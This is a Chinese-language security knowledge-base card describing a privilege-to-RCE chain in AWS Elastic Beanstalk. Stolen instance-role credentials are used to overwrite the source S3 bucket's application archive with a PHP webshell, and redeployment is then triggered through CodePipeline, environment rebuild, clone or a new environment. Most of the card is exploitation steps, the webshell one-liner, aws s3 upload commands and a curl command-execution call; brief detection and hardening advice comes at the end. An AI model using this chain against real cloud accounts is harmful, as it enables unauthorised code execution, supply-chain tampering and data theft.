---
id: cloud-cloud-iam-elasticbeanstalk-source-bucket-codepipeline-redeploy-rce
title: Elastic Beanstalk 源 S3 桶写 webshell 不直接生效：借 CodePipeline（S3 源）/重建/克隆/新建环境触发重新部署得 RCE
type: scenario
domain: cloud
path: cloud/cloud-iam
technique: elasticbeanstalk-source-bucket-codepipeline-redeploy-rce
tags:
- cloud
- aws
- elasticbeanstalk
- s3
- codepipeline
- cicd
- webshell
- rce
- iam
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1360
  verified_at: '2026-12-17T12:48:59+08:00'
  notes: 已对照原文全文核对（原文插图为外链未落地，仅按正文）：EB 实例角色 aws-elasticbeanstalk-ec2-role/AWSElasticBeanstalkWebTier 对 elasticbeanstalk-<region>-<account-id> 桶可读写、上传 webshell 后直接访问 404、CodePipeline（S3 source→EB deploy）自动触发与 rebuild/clone/new environment 三种重新部署路径、源桶默认不加密，均与原文一致；原文未写 CVE 与版本，未设 affected_versions 正确；--force 理由成立（既有卡为桶对象经站点域名直接解析执行，本卡为重部署触发）；无作者/URL/来源。
url: /docs/cloud/cloud-iam/cloud-cloud-iam-elasticbeanstalk-source-bucket-codepipeline-redeploy-rce/
draft: false
kb_aliases:
- Elastic Beanstalk CodePipeline 触发部署 RCE
- EB 源桶上传 webshell 重建环境
- elasticbeanstalk 桶源码覆盖重新部署
- EB environment rebuild clone RCE
- S3 源桶写权限到 RCE
---

## 一句话结论

拿到 Elastic Beanstalk 实例角色凭据并对源 S3 桶（`elasticbeanstalk-<region>-<account-id>`）有写权限时，把含 webshell 的应用归档覆盖上传到桶里并不会自动部署到 EC2（直接访问 404）；但若该桶是 CI/CD（AWS CodePipeline）的 source，上传即触发 pipeline 自动构建部署到 Elastic Beanstalk → webshell 可访问实现 RCE；同样可用「重建现有环境 / 克隆环境 / 用 S3 bucket URL 新建环境」强制从桶重新部署。

## 原理

- **EB 源桶**：Elastic Beanstalk 把应用版本归档（zip/war）存到源 S3 桶 `elasticbeanstalk-<region>-<account-id>`，部署时由 EB 从桶拉取。单纯往桶里放文件不会让正在运行的实例更新（AWS 不会因 S3 对象变化自动重新部署）——原文上传 webshell 后直接访问得到 404。
- **CI/CD 联动**：生产中该应用用 AWS CodePipeline 自动发布（S3 桶作 source、Elastic Beanstalk 作 deploy provider，可跳过 build stage）。源桶里被 pipeline 配置的对象一更新，pipeline 立即触发构建并把新版本部署到 EB 环境，webshell 落到 EC2 上即可执行命令。
- **手动触发重新部署的三种方式**：
  - Rebuild environment：终止并重建所有资源，从 S3 桶部署最新源码；
  - Clone environment：克隆环境会再次从 S3 桶取代码；
  - Create new environment：部署选项之一是从 S3 bucket 选现有归档（给 bucket URL），同样用最新源码部署。
- **相关默认值**：EB 创建的 S3 桶默认不启用加密（对象未加密存储，仅授权用户可访问）；实例角色 `aws-elasticbeanstalk-ec2-role` 的托管策略 `AWSElasticBeanstalkWebTier` 对名字以 `elasticbeanstalk` 开头的桶有递归 list/read/write 权限（所以能按桶名规则直接定位并写源桶）。

## 触发条件

- 已获得 EB 实例角色 `aws-elasticbeanstalk-ec2-role` 的临时凭据（如 SSRF 读 IMDS），且角色带 `AWSElasticBeanstalkWebTier` 等允许写 `elasticbeanstalk-*` 桶的默认策略；
- 知道源桶名（`elasticbeanstalk-<region>-<account-id>`，region/accountId 来自 instance-identity/document）；
- 存在以该桶为 source 的 CodePipeline，或能触发 Rebuild / Clone / 新建环境（控制台或 API 权限/应用所有者）。

## 利用步骤

1. 用凭据拼桶名并列举：`aws s3 ls s3://elasticbeanstalk-<region>-<account-id>/`，找到应用版本归档（zip/war）。
2. 下载归档，在根目录加入 `cmd.php`（`<?php system($_REQUEST['cmd']); ?>`），重新打成同结构 zip。
3. `aws s3 cp app-with-webshell.zip s3://elasticbeanstalk-<region>-<account-id>/` 覆盖上传（CodePipeline 立即触发）。
4. 等 pipeline 部署完成（或在控制台 Rebuild/Clone environment、或用该 S3 bucket URL 新建环境触发部署）。
5. 访问 `https://<站点域名>/cmd.php?cmd=id` 执行命令 → RCE。

## PoC

```bash
# 1) 桶名（region/accountId 来自 /latest/dynamic/instance-identity/document）
aws s3 ls s3://elasticbeanstalk-us-east-1-<account-id>/
# 2) 把 cmd.php 加入应用 zip 后覆盖上传
aws s3 cp app-with-webshell.zip s3://elasticbeanstalk-us-east-1-<account-id>/
# 3) CodePipeline（S3 source → Elastic Beanstalk deploy）自动触发并部署
curl 'https://<site>/cmd.php?cmd=id'
```

## 变体与关联

- 不依赖 pipeline 的直接执行变体（桶对象经站点域名直接解析为 PHP）见 `cloud-cloud-iam-elasticbeanstalk-role-s3-bucket-webshell-rce`。
- 凭据获取链（SSRF → IMDS → aws-elasticbeanstalk-ec2-role → 桶名）见 `cloud-metadata-ssrf-readfile-elasticbeanstalk-role-s3-config-mongodb`。
- 通用模式：CI/CD 的制品库/源码桶可写即供应链写权限 → 自动部署 → RCE（CodeCommit/GitHub Actions artifact/Jenkins 等同理）。
- 基线：EB 源桶默认未加密（原文提到），可顺势读取源码。

## 检测与防御

- 检测：CloudTrail S3 data events 中出现源桶对象的异常 PutObject/覆盖；CodePipeline 非预期构建；Web 根出现 cmd.php 等未知文件。
- 防御：收紧 EB 实例角色权限（运行角色不应能写源桶）；S3 桶版本控制 + 默认加密 + Block Public Access；CloudTrail 数据事件与告警；制品签名/人工审批；强制 IMDSv2。
